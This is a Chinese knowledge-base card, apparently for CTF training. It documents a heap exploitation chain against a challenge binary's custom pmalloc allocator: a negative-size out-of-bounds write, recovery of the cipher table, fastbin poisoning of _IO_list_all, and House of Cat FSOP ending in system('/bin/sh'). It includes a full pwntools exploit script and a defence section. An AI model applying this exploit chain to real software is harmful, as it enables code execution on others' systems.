---
id: binary-pwn-heap-custom-pmalloc-nofit-negative-size-fastbin-io-list-all-house-of-cat
title: 自实现 pmalloc/pfree 库无合适 bin 仍返回堆块：负 size 边界绕过造成超长越界写，恢复伪随机加密表后 fastbin 投毒 _IO_list_all 走 House of Cat
type: scenario
domain: binary
path: binary/pwn/heap
technique: custom-pmalloc-nofit-negative-size-encrypted-fastbin-io-list-all-house-of-cat
tags:
- pwn
- heap
- custom-allocator
- integer-overflow
- negative-size
- fastbin
- safe-linking
- io-list-all
- house-of-cat
- fsop
- prng
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1131
  verified_at: '2026-12-13T07:47:23+08:00'
  notes: 已对照原文全文与18张图片核对：pMalloc上限0xFFFFFFDF+有符号归一化回绕、失败兜底返回chunk+0x10、write_note按sizelist&0x7FFFFFFF取min、srand(time+0x12345)表、fastbin safe-linking投毒_IO_list_all-0x23、fake FILE/wide_data布局均与图11/12/5/8/9/17及exp一致；House of Cat尾链为按exp vtable偏移推断，原文未展示完整触发回显，卡片已注明需按目标libc重核
url: /docs/binary/pwn/heap/binary-pwn-heap-custom-pmalloc-nofit-negative-size-fastbin-io-list-all-house-of-cat/
draft: false
kb_aliases:
- 自实现 malloc 库审计
- pmalloc pfree
- 分配失败不返回 NULL
- 负 size 边界 0xFFFFFFDF
- 超长越界写
- SecretTable 伪随机加密表
- 已知明文恢复加密表
- fastbin safe-linking 投毒
- _IO_list_all 劫持
- House of Cat _IO_wfile_seekoff
- _wide_vtable __overflow system
---

## 一句话结论

当题目自带一套仿 ptmalloc 的 `pmalloc/pfree`，且分配函数在"没有任何 bin 能满足请求"时仍会兜底返回一个堆地址（没有失败返回 NULL），同时 size 校验允许 `0xFFFFFFDF` 这类边界负值进入归一化运算时，负数会在有符号/无符号转换中回绕成一个巨大的内部 size、却被原样记入笔记长度表；后续编辑按记录长度写入即从一个小 chunk 开始形成近 2GB 级的越界写。用这次越界写改写已释放 fastbin 块的 `fd`（safe-linking 编码）即可把一次分配投毒到 `_IO_list_all` 附近，把全局 FILE 链表头换成堆上 fake FILE；程序退出走 `_IO_flush_all_lockp → _IO_wfile_seekoff → _IO_switch_to_wget_mode → _IO_WOVERFLOW`（House of Cat），把 `_wide_vtable+0x18` 的 `__overflow` 槽填成 `system`，以 `_flags` 处的 `/bin/sh` 为参数 getshell。笔记加密模式的密钥表由 `srand(time(0)+常量)` 生成，可复现或用全零明文反推，写入前用逆变换预处理即可。

## 原理

- **分配器语义差异（根因）**：`pMalloc` 先做上限检查 `if (size > 0xFFFFFFDF) return 0;`，再用有符号值归一化 `tmp = ((int)size + 0x17) & ~0xF`。传入 `0xFFFFFFDF`（即 -33）时恰好等于边界而不被拒绝；`(int)size + 0x17 = -10` 转成无符号 64 位为 `0xFFFFFFFFFFFFFFF6`，`& ~0xF` 得 `0xFFFFFFFFFFFFFFF0`——归一化后的 size 巨大，fastbin 分支（`size <= MAX_SIZE`）被跳过，后续所有 bin 的适配比较也不可能满足。
- **失败路径仍返回堆块**：与 ptmalloc 不同，该 `pMalloc` 在所有 bin 查找失败后仍会落到一个兜底的堆分配并返回 `chunk+0x10` 用户指针，而不是返回 NULL；上层 `create_note` 把用户请求的 size 原样存进长度表（`sizelist[idx]`），并不校验分配器实际给出的块大小。
- **长度表驱动的越界写**：`write_note` 取 `size = sizelist[idx] & 0x7FFFFFFF`，写入长度 `len = min(用户长度, size)`。`0xFFFFFFDF & 0x7FFFFFFF = 0x7FFFFFDF`（约 2GB），于是从一个实际很小的 chunk 出发，任意 `len`（几百字节到数 MB）都会通过检查，直接覆盖相邻 chunk 头与数据。这就是"分配用归一化回绕值、记录与拷贝用原始请求值"的口径不一致。
- **为什么负数还能进入加密分支**：`sizelist` 的最高位 `0x80000000` 被复用为"加密模式"标志，而 `0xFFFFFFDF` 的最高位恰好为 1，因此该超大块天然按加密模式读写；`write_note` 读出 32 字节 key 与 salt 后调用 `encrypt(chunk, len, key, key_len, salt)`。
- **加密表可预测/可反推**：初始化函数用 `seed = time(0) + 0x12345; srand(seed); SecretTable[i] = rand() & 0xff` 生成 256 字节替换表，PRNG 种子只依赖时间，可在本地用同一 libc 的 `rand()` 复现；或用已知明文攻击——刚分配的 enc 块内容为全零、key 全零时，`read_note` 解密后输出即等价于表值泄露：`table[i] = -(cipher[i] ^ i) mod 256`。变换式为 `out[i] = i ^ key[i] ^ (in[i] - table[i]) (mod 256)`，攻击者据此实现逆变换 `dec()`，使 `encrypt(dec(payload)) == payload`，从而精确布置堆数据。
- **libc 与堆泄露**：free 一个大于 fastbin 上限的块（如 0x208）后再申请同尺寸，`show` 读出 unsorted bin 残留的 main_arena 指针得 libc 基址（本例题泄漏偏移 `0x1f70e8`）。fastbin 块的 `fd` 采用 safe-linking 风格编码 `fd = next ^ (chunk_addr >> 12)`；链尾 `next=NULL` 时，重申请后读出 `chunk_addr >> 12`，`heapbase = 值 << 12`（要求该块位于堆首个 4KB 页）。
- **fastbin 投毒到 `_IO_list_all`**：再 free 一个 0x68 fastbin 块，用上面的超长越界写在合适偏移构造伪 size `0x71` 并把其 `fd` 改成 `(target - 0x23) ^ (heapbase >> 12)`。两次 `add(0x68)`：第一次取回原块，第二次把 `target-0x23` 当作块返回；该分配器返回 `chunk+0x10` 用户指针，因此编辑偏移 `0x13` 时实际写入地址为 `(target-0x23) + 0x10 + 0x13 = target`，即把 fake FILE 指针写进 `_IO_list_all`（`-0x23` 正是被头部 0x10 与占位 0x13 抵消的偏移）。
- **House of Cat 收尾**：fake FILE 的 `_flags` 处放 `/bin/sh\x00`，`_mode`（+0xc0）=1，`vtable`（+0xd8）= `libc+0x1e8f90`（本例 libc 下使 `vtable+0x18` 槽命中 `_IO_wfile_seekoff`，即 House of Cat 的 `_IO_wfile_jumps+0x30` 错位取法，需按目标 libc 重核符号）；`_wide_data`（+0xa0）指向堆上伪造的 `_IO_wide_data`，其 +0x18=1（`_IO_write_base`）、+0x20=2（`_IO_write_ptr`）满足 `write_ptr > write_base`，+0xe0 的 `_wide_vtable` 指向受控区且 +0x18（`__overflow` 槽）= `system`。程序退出时 `_IO_flush_all_lockp` 走 mode>0 分支调用 `_IO_OVERFLOW`，经 `_IO_wfile_seekoff → _IO_switch_to_wget_mode → _IO_WOVERFLOW` 调到 `system(fp)`，`fp` 起始即 `/bin/sh`。
- **为什么必须走 IO 而不是 hook**：程序全程只调用自带的 `pmalloc/pfree`，从不经过 glibc `malloc/free`，`__malloc_hook/__free_hook` 不会被触发；只能劫持 libc 自身一定会走的 stdio/exit 路径（`_IO_list_all` 遍历）。
- **版本说明**：原文未明确标注版本；按 `_IO_list_all`/`_IO_wfile_jumps` 类偏移与 exp 结构推断为 glibc 2.31 系列家族，其他版本需重新核对结构偏移与 vtable 校验策略。

## 触发条件

- 目标程序使用自实现（非 glibc）的 malloc/free 库，分配函数在无合适 bin 或 size 异常时有兜底返回（不返回 NULL）、或 size 归一化存在有符号/无符号回绕。
- 菜单 size 输入可为负值，且存在能恰好通过上限检查的边界值（本例 `0xFFFFFFDF`）；程序把请求 size 记入长度表并在写接口复用它。
- 有 show/编辑接口：能 free 后重申请读 unsorted bin 残留泄 libc，能从 fastbin 块残留 `fd` 泄堆页。
- 分配器的 fastbin 实现了 safe-linking 风格 `fd` 编码（需要堆页地址才能构造投毒值）。
- 程序以 `exit`/main 返回结束，libc 有 `_IO_list_all`、`_IO_wfile_jumps`/`_IO_wfile_seekoff` 可用；vtable 校验只覆盖主 vtable，`_wide_vtable` 不受检查。
- 笔记加密表可恢复（`srand(time)` 类可复现 PRNG 或已知明文），否则无法保证越界写落点内容正确。

## 利用步骤

1. **泄露 libc**：`add(0, 0x208); add(1, 0x18); delete(0); add(0, 0x208); show(0)`——重新申请读 unsorted bin 残留，减偏移得 libc 基址。
2. **恢复加密表**：`add_enc(2, 0x118)` 创建内容为全零的加密块，`show_enc(2, key="\x00", salt=0)` 把解密输出当作表值泄露 `table[i] = -(cipher[i]^i)`；或本地以相同 libc 复现 `srand(time(0)+0x12345)+rand()`。实现逆变换 `dec()`。
3. **造超大长度块**：`add(3, 0xFFFFFFDF)` 得到一个真实小块但长度表记录约 2GB；`add(4, 0x88); add(5, 0x68)` 布置后续 fastbin 目标。
4. **泄堆**：`delete(5); add(5, 0x68); show(5)` 读出 safe-linking 编码的 `chunk_addr>>12`，`heapbase = 值 << 12`。
5. **投毒 fastbin**：`delete(5)`；用 `edit_enc(3, len, dec(payload))` 的超长写覆盖 chunk5 的 size/fd（伪 size 保持 0x71，fd 写成 `(_IO_list_all - 0x23) ^ (heapbase>>12)`）。
6. **改 `_IO_list_all`**：`add(5, 0x68)` 取回原块；`add(6, 0x68)` 返回 `_IO_list_all-0x23`；`edit(6, 0x1b, b"a"*0x13 + p64(fake_file))` 把 fake FILE 指针写进 `_IO_list_all`。
7. **布置 fake FILE / wide_data / 假 wide 虚表**：在可控块写入 `_flags="/bin/sh"`、`_mode=1`、`_wide_data`、`vtable=libc+0x1e8f90`，wide_data 的 `write_base=1 < write_ptr=2`，`_wide_vtable+0x18 = system`。
8. **触发**：菜单退出（`exit`）→ `_IO_flush_all_lockp` → `_IO_OVERFLOW` → `_IO_wfile_seekoff` → `_IO_switch_to_wget_mode` → `_IO_WOVERFLOW` → `system("/bin/sh")`。

## PoC

```python
from pwn import *
context(os='linux', arch='amd64')

def add(idx, size):
    p.sendlineafter('choice>>', '1'); p.sendlineafter('idx: ', str(idx)); p.sendlineafter('size: ', str(size)); p.sendlineafter('enc?: ', '0')
def add_enc(idx, size):
    p.sendlineafter('choice>>', '1'); p.sendlineafter('idx: ', str(idx)); p.sendlineafter('size: ', str(size)); p.sendlineafter('enc?: ', '1')
def edit(idx, n, cont):
    p.sendlineafter('choice>>', '2'); p.sendlineafter('idx: ', str(idx)); p.sendlineafter('size: ', str(n)); p.sendafter('content: ', cont)
def edit_enc(idx, n, cont, key, salt):
    p.sendlineafter('choice>>', '2'); p.sendlineafter('idx: ', str(idx)); p.sendlineafter('size: ', str(n))
    p.sendafter('content: ', cont); p.sendlineafter('key: ', key); p.sendlineafter('salt: ', str(salt))
def show(idx):
    p.sendlineafter('choice>>', '3'); p.sendlineafter('idx: ', str(idx))
def show_enc(idx, key, salt):
    p.sendlineafter('choice>>', '3'); p.sendlineafter('idx: ', str(idx)); p.sendlineafter('key: ', key); p.sendlineafter('salt: ', str(salt))
def delete(idx):
    p.sendlineafter('choice>>', '4'); p.sendlineafter('idx: ', str(idx))

# 1) libc 泄露
add(0, 0x208); add(1, 0x18); delete(0); add(0, 0x208); show(0)
libc = u64(p.recv(6).ljust(8, b'\x00')) - 0x1f70e8

# 2) 加密表恢复（已知明文：全零块 + 全零 key）
add_enc(2, 0x118)
add(3, 0xffffffdf)      # 无效 size 仍返回堆块；记录长度约 2GB
add(4, 0x88); add(5, 0x68)
show_enc(2, "\x00", 0)
cipher = p.recv(0x100)
secret_table = bytes((-(cipher[i] ^ i)) & 0xff for i in range(0x100))
def dec(plain):
    out = b''
    for i, b in enumerate(plain):
        out += bytes([(i ^ ((b - secret_table[i & 0xff]) & 0xff)) & 0xff])
    return out

# 3) 堆页泄露（safe-linking 编码的 NULL next）
delete(5); add(5, 0x68); show(5)
heapbase = u64(p.recv(8)) << 12

# 4) fastbin 投毒 _IO_list_all，并在退出时触发 House of Cat
delete(5)
payload = b"a" * 0x78 + p64(0x71) + p64((libc + 0x1ed5a0 - 0x23) ^ (heapbase >> 12))
edit_enc(3, 0x88, dec(payload), b"\x00", 0)
add(5, 0x68); add(6, 0x68)
edit(6, 0x1b, b"a" * 0x13 + p64(heapbase + 0x2b0))   # *_IO_list_all = fake FILE

fake_file = b"/bin/sh\x00".ljust(0x28, b"\x00") + p64(1)
fake_file = fake_file.ljust(0xa0, b"\x00") + p64(heapbase + 0x3b0)   # _wide_data
fake_file = fake_file.ljust(0xc0, b"\x00") + p64(1)                  # _mode = 1
fake_file = fake_file.ljust(0xd8, b"\x00") + p64(libc + 0x1e8f90)    # vtable（+0x18='_IO_wfile_seekoff'，按目标 libc 核对）
fake_file = fake_file.ljust(0x100, b"\x00")
fake_wide = b"\x00" * 0x18 + p64(1) + p64(2)                         # write_base < write_ptr
fake_wide = fake_wide.ljust(0x38, b"\x00") + p64(libc.sym['system']) # _wide_vtable+0x18 = __overflow 槽
fake_wide = fake_wide.ljust(0xe0, b"\x00") + p64(heapbase + 0x3b0 + 0x20)  # _wide_vtable
edit(0, len(fake_file) + len(fake_wide), fake_file + fake_wide)

p.recvuntil(">> "); p.sendline("5")                  # exit → _IO_flush_all_lockp → House of Cat
p.interactive()
```

注：偏移 `0x1f70e8`/`0x1ed5a0`/`0x1e8f90` 均来自原文 exp 的目标 libc；`system` 用 `libc.sym` 取。原文未附完整交互回显，最终截图为 shell 下目录列表，未展示读 flag。

## 变体与关联

- **同尾链（House of Cat）**：`[[binary-pwn-heap-house-of-cat-wfile-seekoff-wide-vtable-bypass-vtable-check]]` 用 largebin attack 改 `_IO_list_all`、`_wide_vtable+0x18` 填 `setcontext+61` 做栈迁移；本卡入口是自实现分配器越界写 + fastbin 投毒，且 `__overflow` 槽直接填 `system`（`_flags` 即命令串）。
- **同"越界写改 fastbin/tcache"写原语**：`[[binary-pwn-heap-backward-alloc-size-check-overflow-tcache-io-list-all-apple2]]`（空间检查少算头部改 size 造溢出 + tcache 毒化）与本卡（分配器失败返回 + 长度表口径不一致）是不同根因的同类链；`[[binary-pwn-heap-tcache-poison-io-list-all-house-of-apple2]]` 走 Apple2 的 `_wide_vtable+0x68`，注意与本卡 House of Cat 的 +0x18 槽区分。
- **自实现分配器失败语义族**：`[[binary-pwn-heap-negative-size-malloc-failure-stale-pointer-house-of-cat]]`（glibc malloc 失败后悬垂指针）、`[[binary-pwn-heap-custom-allocator-negative-size-alignment-overflow]]`（自定义分配器对齐回绕造极小块）、`[[binary-pwn-heap-stale-slot-create-failure-uaf]]`（失败路径先写槽）。本卡的差异是"无合适 bin 仍返回堆块 + 长度表记录原始 size"。
- **加密前端变体**：伪随机表换成固定表/流密钥时，可用已知明文差分恢复；有强校验时改走不加密的创建路径或泄漏 key。
- **版本边界**：2.34+ 无 hook 的版本同样可走本尾链；若目标 libc 的 `_IO_wfile_jumps`/`_IO_wfile_seekoff` 偏移不同，需重算 vtable 错位地址；safe-linking 编码在自定义分配器中也可能被换成其他异或密钥。

## 检测与防御

- **分配器实现**：分配失败必须返回 NULL 并让调用方报错；size 在归一化前用无符号类型做上下界检查，避免 `(int)size + 常量` 回绕；不要"找不到 bin 就兜底返回"；返回块时复核实际块大小与请求大小。
- **业务层**：禁止负数 size；长度表应与分配器返回的块大小绑定而不是用户请求值；enc 标志不要复用 size 的高位；free 后置空指针。
- **加密**：密钥/表使用 CSPRNG 而非 `srand(time)`，避免已知明文可恢复；加密前后长度与块大小一致性校验。
- **检测信号**：长度表出现 `0xFFFFFFxx` 等负数；分配器内部归一化 size 为 `0xFFFFFFFF...` 却返回非空；fastbin `fd` 解码后指向 libc 数据段（`_IO_list_all` 附近）；`_IO_list_all` 指向堆、`_flags` 形如 `/bin/sh`、退出阶段调用栈出现 `_IO_wfile_seekoff/_IO_switch_to_wget_mode` 后直接进 `system`。
